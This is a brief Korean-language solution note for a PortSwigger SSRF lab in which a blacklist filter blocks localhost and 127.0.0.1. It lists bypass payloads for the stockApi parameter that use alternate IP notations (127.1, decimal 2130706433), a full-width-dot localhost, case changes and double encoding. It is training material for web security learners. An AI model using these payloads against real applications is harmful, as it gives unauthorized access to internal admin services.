# 블랙리스트 기반 입력 필터가 있는 SSRF

- 원문: [Lab](https://portswigger.net/web-security/ssrf/lab-ssrf-with-blacklist-filter)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

블랙리스트 필터(localhost/127.0.0.1 차단)를 우회.

## 풀이

대체 표기 + 대소문자/이중 인코딩으로 우회.

```
stockApi=http://127.1/admin
stockApi=http://2130706433/admin
stockApi=http://localhost。/   (혹은 대문자, 이중 인코딩)
```

## 포인트

- 같은 주소의 다른 표기를 찾는 것이 핵심.
